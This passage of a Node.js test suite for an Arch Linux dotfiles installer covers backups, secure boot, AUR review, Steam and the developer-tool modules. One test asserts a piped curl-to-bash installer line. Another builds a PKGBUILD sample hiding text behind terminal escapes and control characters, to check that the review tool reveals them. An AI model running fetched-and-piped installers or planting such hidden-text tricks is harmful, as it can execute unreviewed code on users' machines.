        assert.match(runMod("base", { LTS_KERNEL: "yes" }, {}), /Kernel LTS dự phòng/);
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("backup: a repository the key doesn't open → no timer, a warning with what to do; the right key → on, with OnFailure= (audit 5 R5#1)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-bk5-"));
    try {
        const bin = path.join(d, "bin"), home = path.join(d, "home"), repo = path.join(d, "drive/backup"), log = path.join(d, "calls"), warn = path.join(d, "warn");
        fs.mkdirSync(bin); fs.mkdirSync(home); fs.mkdirSync(repo, { recursive: true });
        fs.writeFileSync(path.join(bin, "restic"), `#!/bin/bash
echo "restic $*" >> "${log}"
k=""; for ((i = 1; i <= $#; i++)); do [ "\${!i}" = --password-file ] && { j=$((i + 1)); k="\${!j}"; }; done
case "$*" in
  *" init"*) cp "$k" "${repo}/pw"; touch "${repo}/config"; exit 0 ;;
  *"cat config"*) cmp -s "$k" "${repo}/pw" && exit 0; echo "Fatal: wrong password or no key found" >&2; exit 12 ;;
esac
exit 0`, { mode: 0o755 });
        for (const c of ["systemctl", "paru", "pacman"]) fs.writeFileSync(path.join(bin, c), `#!/bin/sh\necho "${c} $*" >> "${log}"\n[ "${c} $1" = "pacman -Qq" ] && exit 1\nexit 0\n`, { mode: 0o755 });
        fs.writeFileSync(path.join(bin, "sudo"), '#!/bin/sh\nexec "$@"\n', { mode: 0o755 });
        const run = () => spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; . "$T_ROOT/modules/77-backup.sh"; main`], { encoding: "utf8", env: { ...process.env, PATH: bin + ":" + process.env.PATH, HOME: home, DOT_DRY: "0", BACKUP_REPO: repo, DOT_WARNFILE: warn, DOT_LANG: "vi" } });
        const key = path.join(home, ".config/hoangducdt-dot/backup.key"), unit = path.join(home, ".config/systemd/user/hoangducdt-backup.timer");
        fs.writeFileSync(path.join(repo, "config"), ""); fs.writeFileSync(path.join(repo, "pw"), "OLD\n");
        let r = run();
        assert.equal(r.status, 0, "warn, not fail: " + r.stderr);
        assert.ok(!fs.existsSync(key), "no key made for a repository it can't open");
        assert.ok(!fs.existsSync(unit));
        assert.doesNotMatch(fs.existsSync(log) ? fs.readFileSync(log, "utf8") : "", /enable --now/);
        assert.match(fs.readFileSync(warn, "utf8"), /backup\.key/);
        fs.mkdirSync(path.dirname(key), { recursive: true }); fs.writeFileSync(key, "NEW\n"); fs.rmSync(warn); fs.writeFileSync(log, "");
        r = run();
        assert.ok(!fs.existsSync(unit), r.stdout + r.stderr);
        assert.match(fs.readFileSync(log, "utf8"), /restic -r \S+ --password-file \S+ cat config/);
        assert.match(fs.readFileSync(log, "utf8"), /systemctl --user disable --now hoangducdt-backup\.timer/);
        assert.match(fs.readFileSync(log, "utf8"), /systemctl --user reset-failed hoangducdt-backup\.service/);
        assert.doesNotMatch(fs.readFileSync(log, "utf8"), /enable --now/);
        assert.match(fs.readFileSync(warn, "utf8"), /không mở được/);
        fs.writeFileSync(key, "OLD\n"); fs.rmSync(warn); fs.writeFileSync(log, "");
        r = run();
        assert.equal(r.status, 0, r.stderr);
        assert.ok(fs.existsSync(unit));
        assert.match(fs.readFileSync(log, "utf8"), /systemctl --user enable --now hoangducdt-backup\.timer/);
        assert.ok(!fs.existsSync(warn), "no warning");
        const svc = fs.readFileSync(path.join(home, ".config/systemd/user/hoangducdt-backup.service"), "utf8");
        assert.match(svc, /^OnFailure=hoangducdt-backup-failed\.service$/m);
        assert.match(fs.readFileSync(path.join(home, ".config/systemd/user/hoangducdt-backup-failed.service"), "utf8"), /^ExecStart=\S*notify-send -u critical /m);
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("backup: a restic repository with a random key (0600), a daily user timer with keep rules, caches left out; a repository inside home is warned (5.7 C3)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-bk-"));
    try {
        const bin = path.join(d, "bin"), home = path.join(d, "home"), repo = path.join(d, "drive/backup"), log = path.join(d, "calls"); fs.mkdirSync(bin); fs.mkdirSync(home);
        for (const c of ["restic", "systemctl", "paru", "pacman"]) fs.writeFileSync(path.join(bin, c), `#!/bin/sh\necho "${c} $*" >> "${log}"\n[ "${c} $1" = "pacman -Qq" ] && exit 1\n[ "${c}" = restic ] && case "$*" in *init*) touch "${repo}/config" ;; esac\nexit 0\n`, { mode: 0o755 });
        fs.writeFileSync(path.join(bin, "sudo"), '#!/bin/sh\nexec "$@"\n', { mode: 0o755 });
        const run = r => spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; . "$T_ROOT/modules/77-backup.sh"; main`], { encoding: "utf8", env: { ...process.env, PATH: bin + ":" + process.env.PATH, HOME: home, DOT_DRY: "0", BACKUP_REPO: r, DOT_WARNFILE: path.join(d, "warn") } });
        let r = run(repo);
        assert.equal(r.status, 0, r.stdout + r.stderr);
        const key = path.join(home, ".config/hoangducdt-dot/backup.key");
        assert.equal(fs.statSync(key).mode & 0o777, 0o600);
        assert.ok(fs.readFileSync(key, "utf8").trim().length >= 40);
        const calls = fs.readFileSync(log, "utf8");
        assert.match(calls, new RegExp("restic -r " + repo + " --password-file " + key + " init"));
        assert.match(calls, /systemctl --user enable --now hoangducdt-backup\.timer/);
        const svc = fs.readFileSync(path.join(home, ".config/systemd/user/hoangducdt-backup.service"), "utf8");
        assert.match(svc, /backup --one-file-system --exclude-caches --exclude "%h\/\.cache"/);
        assert.match(svc, /forget --keep-daily 7 --keep-weekly 4 --keep-monthly 6 --prune/);
        assert.match(svc, /--exclude "%h\/Pictures\/Wallpapers" --exclude "%h\/Pictures\/Live Wallpapers"/);
        assert.match(fs.readFileSync(path.join(home, ".local/state/hoangducdt-dot/next-steps"), "utf8"), /^backup-key$/m);
        assert.match(fs.readFileSync(path.join(home, ".config/systemd/user/hoangducdt-backup.timer"), "utf8"), /OnCalendar=daily\nPersistent=true/);
        const k1 = fs.readFileSync(key, "utf8"); fs.writeFileSync(log, "");
        run(repo);
        assert.equal(fs.readFileSync(key, "utf8"), k1);
        assert.doesNotMatch(fs.readFileSync(log, "utf8"), / init/);
        r = run(path.join(home, "bk"));
        assert.match(fs.readFileSync(path.join(d, "warn"), "utf8"), /nằm trong home/);
        assert.equal(run("").status, 0); assert.match(fs.readFileSync(path.join(d, "warn"), "utf8"), /Chưa chọn thư mục/);
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("secure boot: keys enrolled only in Setup Mode (with Microsoft's), unsigned EFI files signed; otherwise only said how (5.7 C4)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-sb-"));
    try {
        const efi = path.join(d, "efi"); fs.mkdirSync(efi);
        const sb = json => `case "$*" in "status --json") echo '${json}' ;; verify) echo "✗ /boot/EFI/limine/BOOTX64.EFI is not signed" ;; *) echo "REAL CALL sbctl $*" >&2 ;; esac`;
        let out = runMod("secureboot", {}, { sbctl: sb('{"installed": false, "setup_mode": true, "secure_boot": false}'), sudo: 'exec "$@"' }, { DOT_EFI: efi });
        assert.match(out, /sbctl create-keys/);
        assert.match(out, /sbctl enroll-keys -m/);
        assert.match(out, /sbctl sign -s \/boot\/EFI\/limine\/BOOTX64\.EFI/);
        out = runMod("secureboot", {}, { sbctl: sb('{"installed": false, "setup_mode": false, "secure_boot": false}'), sudo: 'exec "$@"' }, { DOT_EFI: efi });
        assert.doesNotMatch(out, /enroll-keys|create-keys/);
        assert.match(out, /không ở Setup Mode/);
        out = runMod("secureboot", {}, { sbctl: sb("{}") }, { DOT_EFI: path.join(d, "none") });
        assert.match(out, /không khởi động UEFI/);
        fs.mkdirSync(path.join(efi, "efivars"));
        fs.writeFileSync(path.join(efi, "efivars/SetupMode-8be4df61-93ca-11d2-aa0d-00e098032b8c"), Buffer.from([6, 0, 0, 0, 0]));
        out = runMod("secureboot", {}, { sbctl: sb('{"installed": false, "setup_mode": false, "secure_boot": false}') }, { DOT_EFI: efi, DOT_SBCTL_KEYS: path.join(d, "nokeys") });
        assert.doesNotMatch(out, /(pacman|paru)[^\n]*\bsbctl\b/);
        assert.match(out, /không ở Setup Mode/);
        const bare = path.join(d, "bare"); fs.mkdirSync(path.join(bare, "efivars"), { recursive: true });
        out = runMod("secureboot", {}, { sbctl: sb('{"installed": false, "setup_mode": false, "secure_boot": false}') }, { DOT_EFI: bare, DOT_SBCTL_KEYS: path.join(d, "nokeys") });
        assert.doesNotMatch(out, /(pacman|paru)[^\n]*\bsbctl\b/);
        assert.doesNotMatch(out, /khoá của hãng/);
        assert.match(out, /không hỗ trợ Secure Boot/);
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("wallpapers: only the repo's folders stay in ~/Pictures; the user's own files untouched", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-wp-"));
    try {
        const pic = path.join(d, "Pictures"), list = path.join(d, "wallpapers.files");
        const repo = ["README.md", "LICENSE", "copy-mlw.sh", ".gitattributes", ".github/workflows/x.yml", "Wallpapers/a/1.jpg", "Live Wallpapers/b.mp4"];
        for (const f of [...repo, "mine.txt"]) { fs.mkdirSync(path.dirname(path.join(pic, f)), { recursive: true }); fs.writeFileSync(path.join(pic, f), "x"); }
        fs.writeFileSync(list, repo.join("\0") + "\0");
        const r = spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; . "$T_ROOT/modules/85-wallpapers.sh"; wp_media_only "$1" "$2"`, "x", pic, list], { encoding: "utf8" });
        assert.equal(r.status, 0, r.stderr);
        const left = fs.readdirSync(pic).sort();
        assert.deepEqual(left, ["Live Wallpapers", "Wallpapers", "mine.txt"]);
        assert.deepEqual(fs.readFileSync(list, "utf8").split("\0").filter(Boolean), ["Wallpapers/a/1.jpg", "Live Wallpapers/b.mp4"]);
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("sell: the install-time rebuild is the root service, never makepkg under the install's sudo ticket (audit 4 R2#11)", () => {
    const mod = fs.readFileSync(path.join(root, "modules/20-sell.sh"), "utf8");
    assert.match(mod, /qs_rebuild_now\(\) \{ run as_root systemctl start hoangducdt-quickshell-rebuild\.service; \}/);
    assert.doesNotMatch(mod, /run bash "\$\{DOT_QS_REBUILD/);
});

test("home: the old fastfetch function is taken out of a copied config.fish (kept in the backup)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-fish-"));
    try {
        const f = path.join(d, ".config/fish/config.fish");
        fs.mkdirSync(path.dirname(f), { recursive: true });
        const before = "source /x.fish\n\nfunction fastfetch --wraps=fastfetch\n    if true\n        echo a\n    end\nend\n\nset -gx MINE 1\n";
        fs.writeFileSync(f, before);
        const go = () => spawnSync("bash", ["-c", '. "$DOT/lib/common.sh"; . "$DOT/modules/30-home.sh"; BACKUP="$HOME/.bk"; fish_fastfetch_migrate'],
            { encoding: "utf8", env: { ...process.env, DOT: root, HOME: d, DOT_DRY: "0" } });
        let r = go();
        assert.equal(r.status, 0, r.stderr);
        assert.equal(fs.readFileSync(f, "utf8"), "source /x.fish\n\n\nset -gx MINE 1\n");
        assert.equal(fs.readFileSync(path.join(d, ".bk/.config/fish/config.fish.merged-from"), "utf8"), before);
        r = go();
        assert.equal(r.status, 0, r.stderr);
        assert.equal(fs.readFileSync(f, "utf8"), "source /x.fish\n\n\nset -gx MINE 1\n", "nothing more the second time");
        assert.doesNotMatch(fs.readFileSync(path.join(root, "home/.config/fish/config.fish"), "utf8"), /function fastfetch/);
        assert.match(fs.readFileSync(path.join(root, "home/.config/fish/functions/fastfetch.fish"), "utf8"), /kitty-icat/);
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("aur-review.sh --gui-list: the AUR packages of the parts picked only, with the programs picked (4.29)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-aurgl-"));
    try {
        const bin = path.join(d, "bin"); fs.mkdirSync(bin);
        fs.writeFileSync(path.join(bin, "pacman"), `#!/bin/bash
case "$1" in
  -T) shift; [ "$1" = -- ] && shift; printf '%s\\n' "$@"; exit 127 ;;
  -Qq) exit 1 ;;
  -Sp) case "\${!#}" in fcitx5-lotus-bin|quickshell-git|brave-bin|shellaurpkg) exit 1 ;; esac; echo "\${!#}"; exit 0 ;;
esac; exit 0`, { mode: 0o755 });
        const sell = path.join(d, "sell"); fs.mkdirSync(path.join(sell, "packages"), { recursive: true });
        fs.writeFileSync(path.join(sell, "packages/required.txt"), "shellaurpkg\nqt6-base\n");
        const env = { ...process.env, PATH: bin + ":" + process.env.PATH, DOT: root, HOME: d, SELL_DIR: sell, SELL_REPO: "", DOT_LANG: "vi" };
        const list = (...a) => {
            const r = spawnSync("bash", [path.join(root, "scripts/aur-review.sh"), "--gui-list", ...a], { encoding: "utf8", env });
            assert.equal(r.status, 0, r.stderr);
            return r.stdout.trim().split("\n").filter(x => x);
        };
        assert.deepEqual(list("base,input"), ["fcitx5-lotus-bin"]);
        assert.ok(list("apps").includes("brave-bin"), "apps: all by default");
        assert.ok(!list("apps", "--set", "PKGS_APPS=").includes("brave-bin"), "none picked");
        assert.ok(!list("apps", "--set", "PKGS_APPS=discord").includes("brave-bin"), "another picked");
        assert.ok(list("apps", "--set", "PKGS_APPS=discord brave-bin").includes("brave-bin"));
        assert.deepEqual(list("sell"), ["shellaurpkg"], "the shell's own lists");
        assert.deepEqual(list("sell", "--set", "QS_BUILD=git"), ["quickshell-git", "shellaurpkg"], "quickshell-git only when picked");
        assert.deepEqual(list("nosuch,../x"), []);
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("aur-review.sh --gui-fetch / --gui-show / --gui-approve: no TTY; control bytes visible; approved only as shown; a change shows as a diff (4.29)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-aurgf-"));
    try {
        const { bin } = aurBed(d);
        const ver = path.join(d, "ver"); fs.writeFileSync(ver, "1");
        fs.writeFileSync(path.join(bin, "paru"), `#!/bin/bash
[ "$1" = -G ] || exit 3
n="\${!#}"; [ "$n" = missing ] && exit 1
mkdir -p "$n"; printf 'pkgbase = %s\\n\\tdepends = rdep>=1\\n' "$n" > "$n/.SRCINFO"
[ "$n" = aurpkg ] && printf '\\tdepends = auraux\\n' >> "$n/.SRCINFO"
printf '# Contributor: Jos\\303\\251 \\342\\200\\256x\\r\\000\\377\\npkgname=%s\\nbuild() { true \\033[30mHIDDEN-v%s; }\\n' "$n" "$(cat "${ver}")" > "$n/PKGBUILD"
exit 0`, { mode: 0o755 });
        const appr = path.join(d, "state/approved.tsv"), base = path.join(d, "run/aur");
        const env = { ...process.env, PATH: bin + ":" + process.env.PATH, DOT: root, HOME: d, XDG_CACHE_HOME: path.join(d, "cache"), AUR_APPROVED: appr, AUR_REVIEW_TTY: "/nonexistent", DOT_LANG: "vi" };
        const sh = (...a) => spawnSync("bash", [path.join(root, "scripts/aur-review.sh"), ...a], { encoding: "utf8", env, stdio: ["ignore", "pipe", "pipe"] });
        const fetch = () => { const r = sh("--gui-fetch", base, "aurpkg", "missing"); assert.equal(r.status, 0, r.stderr); assert.match(r.stderr, /@step\tfetch\taurpkg\n@step\tgot\taurpkg\t\w+\n@step\tfetch\tauraux\n@step\tgot\tauraux\t\w+\n@step\tfetch\tmissing\n@step\tgot\tmissing\tfailed/, "progress for the window"); return r.stdout.trim().split("\n").map(l => l.split("\t")); };
        let rows = fetch();
        assert.deepEqual(rows.map(r => [r[0], r[2]]), [["aurpkg", "new"], ["auraux", "new"], ["missing", "failed"]], "its AUR dependency too; one not fetched said");
        const [name, hash, , dir] = rows[0];
        let r = sh("--gui-show", name, dir);
        assert.equal(r.status, 0, r.stderr);
        assert.match(r.stdout, /PKGBUILD \(\d+ B\)[\s\S]*==> PKGBUILD[\s\S]*true \^\[\[30mHIDDEN-v1/);
        assert.ok(!r.stdout.includes("\x1b"), "no raw ESC");
        assert.match(r.stdout, /# Contributor: José <U\+202E>x\^M\^@\uFFFD\n/);
        assert.ok(!/[\x00\r\u202e]/.test(r.stdout));
        assert.equal(sh("--gui-show", "../x", dir).status, 2);
        assert.equal(sh("--gui-approve", name, "0".repeat(64), dir).status, 1, "not the hash shown → not approved");
        assert.ok(!fs.existsSync(appr) || !/^aurpkg/m.test(fs.readFileSync(appr, "utf8")));
        assert.equal(sh("--gui-approve", name, hash, dir).status, 0);
        assert.equal(fs.readFileSync(appr, "utf8").trim(), `aurpkg\t${hash}`);
        rows = fetch();
        assert.equal(rows[0][2], "approved");
        assert.match(sh("--gui-show", "aurpkg", rows[0][3]).stdout, /==> PKGBUILD/, "approved and unchanged, read again: every file, not an empty diff");
        assert.equal(fs.readdirSync(base).filter(f => f.startsWith("fetch.")).length, 1, "the older fetch removed");
        fs.writeFileSync(ver, "2");
        rows = fetch();
        assert.equal(rows[0][2], "changed");
        r = sh("--gui-show", "aurpkg", rows[0][3]);
        assert.match(r.stdout, /^\+build\(\) \{ true \^\[\[30mHIDDEN-v2; \}/m, r.stdout);
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("gaming: no MangoHud / goverlay; the shell's FPS layer is built after the packages (sell 5.72)", () => {
    const out = runMod("gaming", { GPU: "nvidia" }, { ufw: "exit 0" });
    assert.match(out, /pkg_install cachyos-gaming-meta steam gamescope lutris heroic-games-launcher faugus-launcher proton-ge-custom-bin gamemode lib32-gamemode wqy-zenhei xorg-fonts-misc vulkan-headers\n/, out);
    assert.doesNotMatch(out, /mangohud|goverlay|cachyos-gaming-applications/i);
    assert.match(out, /\[dry-run\] untrusted \S*\/sell\/scripts\/fps-layer-build\.sh\n/, out);
    const none = runMod("gaming", { GPU: "nvidia", PKGS_GAMING: "" }, { ufw: "exit 0" });
    assert.doesNotMatch(none, /pkg_install [^\n]*(cachyos-gaming|vulkan-headers)|fps-layer-build/);
    assert.ok(!fs.existsSync(path.join(root, "home", ".config", "MangoHud")), "MangoHud's config templates are gone");
});

test("steam: Steam running → the script says so with its own code and the module is a warning, not ok", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-steam-run-"));
    try {
        const bin = path.join(d, "bin"); fs.mkdirSync(bin);
        fs.writeFileSync(path.join(bin, "pgrep"), "#!/bin/sh\nexit 0\n", { mode: 0o755 });
        const env = { ...process.env, PATH: bin + ":" + process.env.PATH, HOME: d, STEAM_LIBS: path.join(d, "L"), DOT_LANG: "en" };
        const r = spawnSync("bash", [path.join(root, "scripts/steam-libraries.sh")], { encoding: "utf8", env });
        assert.equal(r.status, 75, r.stderr);
        const warn = path.join(d, "warn");
        const m = spawnSync("bash", ["-c", '. "$T_ROOT/lib/common.sh"; . "$T_ROOT/modules/75-steam.sh"; export STEAM_LIBS="$T_LIBS"; main; echo "rc=$?"'],
            { encoding: "utf8", env: { ...env, T_ROOT: root, T_LIBS: env.STEAM_LIBS, DOT: root, DOT_DRY: "0", DOT_WARNFILE: warn } });
        assert.match(m.stdout, /rc=0/);
        assert.match(fs.existsSync(warn) ? fs.readFileSync(warn, "utf8") : "", /Steam is running.*--repair steam/);
        assert.ok(!fs.existsSync(path.join(d, ".local/share/Steam/config/libraryfolders.vdf")));
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("steam-libraries: no account yet → says the default is picked at the first install; a broken marker is replaced (kept aside)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-steam-l8-"));
    try {
        const bin = path.join(d, "bin"); fs.mkdirSync(bin);
        fs.writeFileSync(path.join(bin, "pgrep"), "#!/bin/sh\nexit 1\n", { mode: 0o755 });
        const lib = path.join(d, "Games");
        fs.mkdirSync(lib); fs.writeFileSync(path.join(lib, "libraryfolder.vdf"), '"libraryfolder"\n{\n\t"label"\t\t""\n}\n');
        const r = spawnSync("bash", [path.join(root, "scripts/steam-libraries.sh")], { encoding: "utf8", env: { ...process.env, PATH: bin + ":" + process.env.PATH, HOME: d, STEAM_LIBS: lib, STEAM_DEFAULT_LIBRARY: lib } });
        assert.equal(r.status, 0, r.stderr);
        assert.doesNotMatch(r.stdout, /★ mặc định: \//, "nothing set: not said to be");
        assert.match(r.stdout, /khi cài game đầu tiên/);
        assert.match(fs.readFileSync(path.join(lib, "libraryfolder.vdf"), "utf8"), /"contentid"/);
        assert.ok(fs.existsSync(path.join(lib, "libraryfolder.vdf.bad")));
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("claude: its installer runs with the login shell as SHELL, not the session's old one", () => {
    const src = fs.readFileSync(path.join(root, "modules/81-claude.sh"), "utf8");
    assert.match(src, /login="\$\(getent passwd [^\n]*cut -d: -f7\)"/);
    assert.match(src, /SHELL="\$\{login:-\$SHELL\}" untrusted bash -c 'set -o pipefail; curl -fsSL https:\/\/claude\.ai\/install\.sh \| bash'/);
});

test("backup: leaves the backup-key step once the backups are on", () => {
    const out = runMod("backup", { BACKUP_REPO: "/srv/bk" }, { restic: "exit 0", findmnt: "echo /" });
    assert.match(out, /^\[dry-run\] next_step backup-key$/m, out);
});

test("dev / printing: npm -g goes to ~/.local; the manual first-use steps are said", () => {
    const out = runMod("dev", {}, { npm: 'case "$*" in "config get prefix") echo /usr;; esac', gh: "exit 1", id: "echo users", "playwright-cli": "exit 0", rustup: "exit 0" });
    assert.match(out, /npm config set prefix .*\/\.local/);
    assert.match(out, /gh auth login/);
    assert.match(out, /playwright-cli install-browser/);
    assert.match(out, /docker/i);
    assert.match(out, /(đăng nhập lại|log in again)/);
    const pr = runMod("printing", {}, {});
    assert.match(pr, /hp-plugin/);
});

test("drives: a mounted drive the user cannot write — empty: given to the user; with files: said", asUser, () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-drw-"));
    try {
        const empty = path.join(d, "empty"), full = path.join(d, "full");
        fs.mkdirSync(path.join(empty, "lost+found"), { recursive: true }); fs.mkdirSync(full); fs.writeFileSync(path.join(full, "x"), "");
        fs.chmodSync(empty, 0o555); fs.chmodSync(full, 0o555);
        const go = mp => spawnSync("bash", ["-c", '. "$T_ROOT/lib/common.sh"; . "$T_ROOT/modules/72-drives.sh"; drive_writable "$1"', "x", mp], { encoding: "utf8", env: { ...process.env, T_ROOT: root, DOT_DRY: "1", USER: "u" } });
        assert.match(go(empty).stdout, /\[dry-run\] sudo chown u: .*empty$/m);
        const r = go(full);
        assert.doesNotMatch(r.stdout, /\[dry-run\] sudo chown/);
        assert.match(r.stdout, /sudo chown u: .*full/);
        fs.chmodSync(empty, 0o755); fs.chmodSync(full, 0o755);
        assert.equal(go(full).stdout, "");
    } finally { fs.chmodSync(path.join(d, "empty"), 0o755); fs.chmodSync(path.join(d, "full"), 0o755); fs.rmSync(d, { recursive: true, force: true }); }
});

test("claude: the installer download failing, or no claude after it, fails the module (audit 7)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-claude-"));
    try {
        const bin = path.join(d, "bin"); fs.mkdirSync(bin);
        const run = (curl) => {
            fs.writeFileSync(path.join(bin, "curl"), "#!/bin/sh\n" + curl + "\n", { mode: 0o755 });
            return spawnSync("bash", ["-c", '. "$T_ROOT/lib/common.sh"; . "$T_ROOT/modules/81-claude.sh"; main; echo "rc=$?"'],
                { encoding: "utf8", env: { ...process.env, PATH: bin + ":" + process.env.PATH, HOME: path.join(d, "h"), T_ROOT: root, DOT: root, DOT_DRY: "0" } });
        };
        fs.mkdirSync(path.join(d, "h"));
        assert.match(run("echo 'curl: (22) The requested URL returned error: 403' >&2; exit 22").stdout, /rc=1/, "curl failed");
        assert.match(run("echo 'echo installed'").stdout, /rc=1/, "the installer ran but left no ~/.local/bin/claude");
        const ok = run(`echo 'mkdir -p "$HOME/.local/bin"; printf "#!/bin/sh\\necho 2.0.0\\n" > "$HOME/.local/bin/claude"; chmod +x "$HOME/.local/bin/claude"'`);
        assert.match(ok.stdout, /rc=0/, ok.stderr);
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("next_step: the manual steps of codex, claude, dev and fingerprint are left for the shell, with ids it knows (audit 7 R4#F9)", () => {
    const want = { "82-codex.sh": ["codex-login"], "81-claude.sh": ["claude-login"], "60-dev.sh": ["gh-login", "gh-codeql", "playwright-browser"], "94-fingerprint.sh": ["fingerprint-enroll"], "76-onedrive.sh": ["sell-onedrive-login"], "78-gdrive.sh": ["sell-gdrive-login"] };
    for (const [f, ids] of Object.entries(want)) {
        const src = fs.readFileSync(path.join(root, "modules", f), "utf8");
        for (const id of ids) assert.match(src, new RegExp("next_step " + id + "\\b"), f + ": " + id);
    }
    const sell = path.join(root, "..", "hoangducdt-sell", "lib", "nextsteps.js");
    if (!fs.existsSync(sell)) return;
    const known = Object.keys(require(sell).STEPS);
    for (const f of fs.readdirSync(path.join(root, "modules")))
        for (const m of fs.readFileSync(path.join(root, "modules", f), "utf8").matchAll(/next_step ([a-z0-9-]+)/g))
            assert.ok(known.includes(m[1]), f + ": next_step " + m[1] + " is not a step the shell knows");
});

test("codex: the ChatGPT desktop app comes with the CLI, also when a codex of the user's own is kept", () => {
    const fresh = runMod("codex", { GPU: "nvidia" }, { codex: "exit 1" });
    assert.match(fresh, /pkg_install openai-codex$/m);
    assert.match(fresh, /pkg_install chatgpt-desktop$/m);
    const own = runMod("codex", { GPU: "nvidia" }, { codex: "echo codex-cli 9.9" });
    assert.doesNotMatch(own, /pkg_install openai-codex/);
    assert.match(own, /pkg_install chatgpt-desktop$/m);
});

function devSdk(opts = {}) {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-sdk-"));
    const bin = path.join(d, "bin"), home = path.join(d, "home"), pay = path.join(d, "pay"), sys = path.join(d, "sys"), stage = path.join(d, "stage");
    for (const x of [bin, home, pay, stage]) fs.mkdirSync(x);
    const put = (root, rel, body) => { fs.mkdirSync(path.dirname(path.join(root, rel)), { recursive: true }); fs.writeFileSync(path.join(root, rel), body); };
    if (!opts.noSystem) {
        put(sys, "dotnet", "arch-host"); fs.chmodSync(path.join(sys, "dotnet"), 0o755);
        for (const rel of ["host/fxr/11.0.1/libhostfxr.so", "sdk/11.0.101/dotnet.dll", "sdk/10.0.116/dotnet.dll", "shared/Microsoft.NETCore.App/10.0.16/x",
            "packs/Microsoft.NETCore.App.Ref/10.0.16/x", "templates/10.0.16/x", "sdk-manifests/10.0.100/x"]) put(sys, rel, "arch");
    }
    for (const [rel, body] of Object.entries(opts.old || {})) put(sys, rel, body);
    if (opts.mark) fs.writeFileSync(path.join(sys, ".hoangducdt-dot-sdk10"), opts.mark.join("\n") + "\n");
    const v = opts.v || "10.0.405";
    for (const [rel, body] of [["dotnet", "ms-host"], ["host/fxr/10.0.16/libhostfxr.so", "ms"], [`sdk/${v}/dotnet.dll`, v], [`sdk/${v}/x/y.dll`, "y"],
        ["shared/Microsoft.NETCore.App/10.0.16/x", "ms-rt"], ["packs/Microsoft.NETCore.App.Ref/10.0.16/x", "ms-ref"],
        ["sdk-manifests/10.0.100/x", "ms-m1"], ["sdk-manifests/10.0.400/x", "m"], ["templates/10.0.16/x", "ms-t"]]) put(pay, rel, body);
    const tgz = path.join(d, "sdk.tar.gz");
    spawnSync("tar", ["-czf", tgz, "-C", pay, "."]);
    const sha = require("crypto").createHash("sha512").update(fs.readFileSync(tgz)).digest("hex");
    const files = (ver, hash) => [{ name: "dotnet-sdk-linux-x64.tar.gz", rid: "linux-x64", url: `https://builds.dotnet.microsoft.com/dotnet/Sdk/${ver}/x.tar.gz`, hash },
        { name: "dotnet-sdk-linux-arm64.tar.gz", rid: "linux-arm64", url: `https://builds.dotnet.microsoft.com/dotnet/Sdk/${ver}/a.tar.gz`, hash: sha }];
    const releases = opts.releases || [
        { runtime: { version: "10.0.17" }, sdk: { version: "10.0.406", files: files("10.0.406", sha) } },
        { runtime: { version: "10.0.16" }, sdks: [{ version: v, files: files(v, opts.badHash ? "0".repeat(128) : sha) }, { version: "10.0.116", files: files("10.0.116", sha) }] }];
    const rel = path.join(d, "releases.json");
    fs.writeFileSync(rel, JSON.stringify({ "latest-sdk": "10.0.406", releases }));
    fs.writeFileSync(path.join(bin, "sudo"), '#!/bin/sh\necho "sudo $*" >&2\ncase "$*" in *" /etc/"*) exit 0;; esac\nexec "$@"\n', { mode: 0o755 });
    fs.writeFileSync(path.join(bin, "pacman"), `#!/bin/sh
case "$1" in
  -Q) [ -n "$T_RT" ] && echo "dotnet-runtime-10.0 $T_RT" || exit 1 ;;
  -Qqo) for o in $T_OWNED; do [ "$3" = "$T_SYS/$o" ] && { echo pkg; exit 0; }; done; exit 1 ;;
esac`, { mode: 0o755 });
    fs.writeFileSync(path.join(bin, "curl"), opts.offline ? '#!/bin/sh\necho "curl $*" >&2\nexit 7\n'
        : '#!/bin/sh\necho "curl $*" >&2\nout=""; while [ $# -gt 1 ]; do [ "$1" = -o ] && out="$2"; shift; done\ncase "$1" in *releases.json) cp "$REL" "$out";; *) echo "curl-archive" >&2; cp "$TGZ" "$out";; esac\n', { mode: 0o755 });
    const planf = path.join(d, "plan");
    const r = spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; . "$T_ROOT/modules/60-dev.sh"; ${opts.call || "dotnet_sdk10"}`], { encoding: "utf8", env: { ...process.env, PATH: bin + ":" + process.env.PATH, HOME: home, XDG_CACHE_HOME: "",
        DOT_DRY: opts.dry ? "1" : "0", DOT_PLAN: opts.dry ? planf : "", T_ROOT: root, REL: rel, TGZ: tgz, BACKUP: path.join(home, ".dotfiles-backup/20260101-000000"),
        DOTNET_SYSTEM: sys, DOTNET_STAGE: stage, T_SYS: sys, T_RT: opts.rt === undefined ? "10.0.16.sdk116-1" : opts.rt, T_OWNED: (opts.owned || []).join(" ") } });
    const all = {};
    if (fs.existsSync(sys)) for (const f of fs.readdirSync(sys, { recursive: true })) if (fs.statSync(path.join(sys, f)).isFile()) all[f] = fs.readFileSync(path.join(sys, f), "utf8");
    const read = f => f in all ? all[f] : null;
